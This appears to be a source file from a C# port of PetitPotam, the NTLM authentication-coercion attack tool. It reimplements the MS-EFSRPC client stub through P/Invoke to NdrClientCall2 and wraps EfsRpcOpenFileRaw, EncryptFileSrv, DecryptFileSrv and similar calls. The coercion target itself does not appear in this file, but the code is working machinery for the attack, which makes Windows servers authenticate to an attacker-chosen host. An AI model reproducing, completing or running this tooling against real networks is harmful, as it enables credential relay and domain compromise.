using System;
using System.Runtime.InteropServices;

namespace PetitPotam.CSharp
{
    /// <summary>
    /// Managed EFS RPC stub using NdrClientCall2 (rpcrt4.dll).
    /// Replaces the native PetitPotam.EfsStub.dll with pure .NET + P/Invoke.
    /// </summary>
    internal static class EfsRpcNdr
    {
        private const string Rpcrt4 = "rpcrt4.dll";

        #region Native structures (x86 layout)

        [StructLayout(LayoutKind.Sequential, Pack = 4)]
        private struct RPC_SYNTAX_IDENTIFIER
        {
            public Guid SyntaxGuid;
            public ushort MajorVersion;
            public ushort MinorVersion;
        }

        [StructLayout(LayoutKind.Sequential, Pack = 4)]
        private struct RPC_CLIENT_INTERFACE
        {
            public uint Length;
            public RPC_SYNTAX_IDENTIFIER InterfaceId;
            public RPC_SYNTAX_IDENTIFIER TransferSyntax;
            public IntPtr DispatchTable;
            public uint RpcProtseqEndpointCount;
            public IntPtr RpcProtseqEndpoint;
            public UIntPtr Reserved;
            public IntPtr InterpreterInfo;
            public uint Flags;
        }

        [StructLayout(LayoutKind.Sequential, Pack = 4)]
        private struct MIDL_STUB_DESC
        {
            public IntPtr RpcInterfaceInformation;
            public IntPtr pfnAllocate;
            public IntPtr pfnFree;
            public IntPtr pAutoHandle;
            public IntPtr apfnNdrRundownRoutines;
            public IntPtr aGenericBindingRoutinePairs;
            public IntPtr apfnExprEval;
            public IntPtr aXmitQuintuple;
            public IntPtr pFormatTypes;
            public int fCheckBounds;
            public uint Version;
            public IntPtr pMallocFreeStruct;
            public int MIDLVersion;
            public IntPtr CommFaultOffsets;
            public IntPtr aUserMarshalQuadruple;
            public IntPtr NotifyRoutineTable;
            public UIntPtr mFlags;
            public IntPtr CsRoutineTables;
            public IntPtr ProxyServerInfo;
            public IntPtr pExprInfo;
        }

        [StructLayout(LayoutKind.Explicit)]
        private struct CLIENT_CALL_RETURN
        {
            [FieldOffset(0)] public IntPtr Pointer;
            [FieldOffset(0)] public int Simple;
        }

        #endregion

        #region NdrClientCall2

        [DllImport(Rpcrt4, CallingConvention = CallingConvention.Cdecl, ExactSpelling = true)]
        private static extern CLIENT_CALL_RETURN NdrClientCall2(
            IntPtr pStubDescriptor,
            IntPtr pFormatString,
            IntPtr pArgumentList);

        #endregion

        #region Allocators (must stay alive for process)

        private static readonly MidlAllocateDelegate s_allocate = MidlAllocate;
        private static readonly MidlFreeDelegate s_free = MidlFree;

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate IntPtr MidlAllocateDelegate(UIntPtr size);

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void MidlFreeDelegate(IntPtr p);

        private static IntPtr MidlAllocate(UIntPtr size)
        {
            return Marshal.AllocHGlobal((int)size.ToUInt32());
        }

        private static void MidlFree(IntPtr p)
        {
            if (p != IntPtr.Zero)
                Marshal.FreeHGlobal(p);
        }

        #endregion

        #region Stub descriptor and RPC interface (pinned)

        private static readonly GCHandle s_typeFormatHandle;
        private static readonly GCHandle s_procFormatHandle;
        private static readonly GCHandle s_interfaceHandle;
        private static readonly GCHandle s_stubDescHandle;
        private static readonly IntPtr s_stubDescPtr;
        private static readonly IntPtr s_autoBindHandlePtr;
        private static readonly byte[] s_autoBindHandle = new byte[4]; // handle_t is a pointer, 4 bytes on x86

        static EfsRpcNdr()
        {
            if (EfsFormatStrings.TypeFormat == null || EfsFormatStrings.ProcFormat == null)
                throw new InvalidOperationException("EFS format strings not loaded. Ensure EfsTypeFormat.bin and EfsProcFormat.bin are embedded.");

            s_typeFormatHandle = GCHandle.Alloc(EfsFormatStrings.TypeFormat, GCHandleType.Pinned);
            s_procFormatHandle = GCHandle.Alloc(EfsFormatStrings.ProcFormat, GCHandleType.Pinned);
            s_autoBindHandlePtr = Marshal.AllocHGlobal(4);
            Marshal.WriteIntPtr(s_autoBindHandlePtr, IntPtr.Zero);

            var iface = new RPC_CLIENT_INTERFACE
            {
                Length = (uint)Marshal.SizeOf(typeof(RPC_CLIENT_INTERFACE)),
                InterfaceId = new RPC_SYNTAX_IDENTIFIER
                {
                    SyntaxGuid = new Guid(0xc681d488, 0xd850, 0x11d0, 0x8c, 0x52, 0x00, 0xc0, 0x4f, 0xd9, 0x0f, 0x7e),
                    MajorVersion = 1,
                    MinorVersion = 0
                },
                TransferSyntax = new RPC_SYNTAX_IDENTIFIER
                {
                    SyntaxGuid = new Guid(0x8a885d04, 0x1ceb, 0x11c9, 0x9f, 0xe8, 0x08, 0x00, 0x2b, 0x10, 0x48, 0x60),
                    MajorVersion = 2,
                    MinorVersion = 0
                },
                DispatchTable = IntPtr.Zero,
                RpcProtseqEndpointCount = 0,
                RpcProtseqEndpoint = IntPtr.Zero,
                Reserved = UIntPtr.Zero,
                InterpreterInfo = IntPtr.Zero,
                Flags = 0x00000001u
            };

            var stubDesc = new MIDL_STUB_DESC
            {
                RpcInterfaceInformation = IntPtr.Zero, // set below
                pfnAllocate = Marshal.GetFunctionPointerForDelegate(s_allocate),
                pfnFree = Marshal.GetFunctionPointerForDelegate(s_free),
                pAutoHandle = s_autoBindHandlePtr,
                apfnNdrRundownRoutines = IntPtr.Zero,
                aGenericBindingRoutinePairs = IntPtr.Zero,
                apfnExprEval = IntPtr.Zero,
                aXmitQuintuple = IntPtr.Zero,
                pFormatTypes = s_typeFormatHandle.AddrOfPinnedObject(),
                fCheckBounds = 1,
                Version = 0x50002,
                pMallocFreeStruct = IntPtr.Zero,
                MIDLVersion = 0x801026e,
                CommFaultOffsets = IntPtr.Zero,
                aUserMarshalQuadruple = IntPtr.Zero,
                NotifyRoutineTable = IntPtr.Zero,
                mFlags = (UIntPtr)1,
                CsRoutineTables = IntPtr.Zero,
                ProxyServerInfo = IntPtr.Zero,
                pExprInfo = IntPtr.Zero
            };

            s_interfaceHandle = GCHandle.Alloc(iface, GCHandleType.Pinned);
            stubDesc.RpcInterfaceInformation = s_interfaceHandle.AddrOfPinnedObject();
            s_stubDescHandle = GCHandle.Alloc(stubDesc, GCHandleType.Pinned);
            s_stubDescPtr = s_stubDescHandle.AddrOfPinnedObject();
        }

        #endregion

        #region Proc format string offsets (from ms-efsrpc_c.c)

        private const int OffsetOpenFileRaw = 0;
        private const int OffsetEncryptFileSrv = 184;
        private const int OffsetDecryptFileSrv = 224;
        private const int OffsetQueryUsersOnFile = 270;
        private const int OffsetQueryRecoveryAgents = 316;
        private const int OffsetRemoveUsersFromFile = 362;
        private const int OffsetAddUsersToFile = 408;

        #endregion

        #region EFS RPC wrappers

        public static int EfsRpcOpenFileRaw(IntPtr bindingHandle, out IntPtr hContext, string fileName, int flags)
        {
            hContext = IntPtr.Zero;
            IntPtr hContextSlot = Marshal.AllocHGlobal(4);
            Marshal.WriteInt32(hContextSlot, 0);
            try
            {
                IntPtr pathPtr = Marshal.StringToCoTaskMemUni(fileName);
                try
                {
                    int argSize = 4 + 4 + 4 + 4; // handle, ptr to context, ptr to string, long
                    IntPtr args = Marshal.AllocHGlobal(argSize);
                    try
                    {
                        Marshal.WriteIntPtr(args, 0, bindingHandle);
                        Marshal.WriteIntPtr(args, 4, hContextSlot);
                        Marshal.WriteIntPtr(args, 8, pathPtr);
                        Marshal.WriteInt32(args, 12, flags);

                        IntPtr procFormat = IntPtr.Add(s_procFormatHandle.AddrOfPinnedObject(), OffsetOpenFileRaw);
                        CLIENT_CALL_RETURN ret = NdrClientCall2(s_stubDescPtr, procFormat, args);
                        hContext = Marshal.ReadIntPtr(hContextSlot);
                        return ret.Simple;
                    }
                    finally { Marshal.FreeHGlobal(args); }
                }
                finally { Marshal.FreeCoTaskMem(pathPtr); }
            }
            finally { Marshal.FreeHGlobal(hContextSlot); }
        }

        public static int EfsRpcEncryptFileSrv(IntPtr bindingHandle, string fileName)
        {
            IntPtr pathPtr = Marshal.StringToCoTaskMemUni(fileName);
            try
            {
                IntPtr args = Marshal.AllocHGlobal(8);
                try
                {
                    Marshal.WriteIntPtr(args, 0, bindingHandle);
                    Marshal.WriteIntPtr(args, 4, pathPtr);
                    IntPtr procFormat = IntPtr.Add(s_procFormatHandle.AddrOfPinnedObject(), OffsetEncryptFileSrv);
                    CLIENT_CALL_RETURN ret = NdrClientCall2(s_stubDescPtr, procFormat, args);
                    return ret.Simple;
                }
                finally { Marshal.FreeHGlobal(args); }
            }
            finally { Marshal.FreeCoTaskMem(pathPtr); }
        }

        public static int EfsRpcDecryptFileSrv(IntPtr bindingHandle, string fileName, uint openFlag)
        {
            IntPtr pathPtr = Marshal.StringToCoTaskMemUni(fileName);
            try
            {
                IntPtr args = Marshal.AllocHGlobal(12);
                try
                {
                    Marshal.WriteIntPtr(args, 0, bindingHandle);
                    Marshal.WriteIntPtr(args, 4, pathPtr);
                    Marshal.WriteInt32(args, 8, (int)openFlag);
                    IntPtr procFormat = IntPtr.Add(s_procFormatHandle.AddrOfPinnedObject(), OffsetDecryptFileSrv);
                    CLIENT_CALL_RETURN ret = NdrClientCall2(s_stubDescPtr, procFormat, args);
                    return ret.Simple;
                }
                finally { Marshal.FreeHGlobal(args); }
            }
            finally { Marshal.FreeCoTaskMem(pathPtr); }
        }

        public static uint EfsRpcQueryUsersOnFile(IntPtr bindingHandle, string fileName, out IntPtr users)
        {
            users = IntPtr.Zero;
            IntPtr usersSlot = Marshal.AllocHGlobal(4);
            Marshal.WriteInt32(usersSlot, 0);
            try
            {
                IntPtr pathPtr = Marshal.StringToCoTaskMemUni(fileName);
                try
                {
                    IntPtr args = Marshal.AllocHGlobal(12);
                    try
                    {
                        Marshal.WriteIntPtr(args, 0, bindingHandle);
                        Marshal.WriteIntPtr(args, 4, pathPtr);
                        Marshal.WriteIntPtr(args, 8, usersSlot);
                        IntPtr procFormat = IntPtr.Add(s_procFormatHandle.AddrOfPinnedObject(), OffsetQueryUsersOnFile);
                        CLIENT_CALL_RETURN ret = NdrClientCall2(s_stubDescPtr, procFormat, args);
                        users = Marshal.ReadIntPtr(usersSlot);
                        return (uint)ret.Simple;
                    }
                    finally { Marshal.FreeHGlobal(args); }
                }
                finally { Marshal.FreeCoTaskMem(pathPtr); }
            }
            finally { Marshal.FreeHGlobal(usersSlot); }
        }

        public static uint EfsRpcQueryRecoveryAgents(IntPtr bindingHandle, string fileName, out IntPtr recoveryAgents)
        {
            recoveryAgents = IntPtr.Zero;
            IntPtr outSlot = Marshal.AllocHGlobal(4);
            Marshal.WriteInt32(outSlot, 0);
            try
            {
                IntPtr pathPtr = Marshal.StringToCoTaskMemUni(fileName);
                try
                {
                    IntPtr args = Marshal.AllocHGlobal(12);
                    try
                    {
                        Marshal.WriteIntPtr(args, 0, bindingHandle);
                        Marshal.WriteIntPtr(args, 4, pathPtr);
                        Marshal.WriteIntPtr(args, 8, outSlot);
                        IntPtr procFormat = IntPtr.Add(s_procFormatHandle.AddrOfPinnedObject(), OffsetQueryRecoveryAgents);
                        CLIENT_CALL_RETURN ret = NdrClientCall2(s_stubDescPtr, procFormat, args);
                        recoveryAgents = Marshal.ReadIntPtr(outSlot);
                        return (uint)ret.Simple;
                    }
                    finally { Marshal.FreeHGlobal(args); }
                }
                finally { Marshal.FreeCoTaskMem(pathPtr); }
            }
            finally { Marshal.FreeHGlobal(outSlot); }
        }

        public static uint EfsRpcRemoveUsersFromFile(IntPtr bindingHandle, string fileName, IntPtr users)
        {
            IntPtr pathPtr = Marshal.StringToCoTaskMemUni(fileName);
            try
            {
                IntPtr args = Marshal.AllocHGlobal(12);
                try
                {
                    Marshal.WriteIntPtr(args, 0, bindingHandle);
                    Marshal.WriteIntPtr(args, 4, pathPtr);
                    Marshal.WriteIntPtr(args, 8, users);
                    IntPtr procFormat = IntPtr.Add(s_procFormatHandle.AddrOfPinnedObject(), OffsetRemoveUsersFromFile);
                    CLIENT_CALL_RETURN ret = NdrClientCall2(s_stubDescPtr, procFormat, args);
                    return (uint)ret.Simple;
                }
                finally { Marshal.FreeHGlobal(args); }
            }
            finally { Marshal.FreeCoTaskMem(pathPtr); }
        }

        public static uint EfsRpcAddUsersToFile(IntPtr bindingHandle, string fileName, IntPtr encryptionCertificates)
        {
            IntPtr pathPtr = Marshal.StringToCoTaskMemUni(fileName);
            try
            {
                IntPtr args = Marshal.AllocHGlobal(12);
                try
                {
                    Marshal.WriteIntPtr(args, 0, bindingHandle);
                    Marshal.WriteIntPtr(args, 4, pathPtr);
                    Marshal.WriteIntPtr(args, 8, encryptionCertificates);
                    IntPtr procFormat = IntPtr.Add(s_procFormatHandle.AddrOfPinnedObject(), OffsetAddUsersToFile);
                    CLIENT_CALL_RETURN ret = NdrClientCall2(s_stubDescPtr, procFormat, args);
                    return (uint)ret.Simple;
                }
                finally { Marshal.FreeHGlobal(args); }
            }
            finally { Marshal.FreeCoTaskMem(pathPtr); }
        }

        #endregion
    }

    /// <summary>
    /// Embedded EFS NDR format strings (575 + 1705 bytes). Populated from EfsTypeFormat.bin and EfsProcFormat.bin.
    /// </summary>
    internal static class EfsFormatStrings
    {
        public static readonly byte[] TypeFormat = LoadResource("EfsTypeFormat.bin", 575);
        public static readonly byte[] ProcFormat = LoadResource("EfsProcFormat.bin", 1705);

        private static byte[] LoadResource(string name, int expectedSize)
        {
            var asm = typeof(EfsFormatStrings).Assembly;
            using (var stream = asm.GetManifestResourceStream("PetitPotam.CSharp." + name))
            {
                if (stream == null)
                    return null;
                var buf = new byte[expectedSize];
                int read = stream.Read(buf, 0, expectedSize);
                if (read != expectedSize)
                    return null;
                return buf;
            }
        }
    }
}
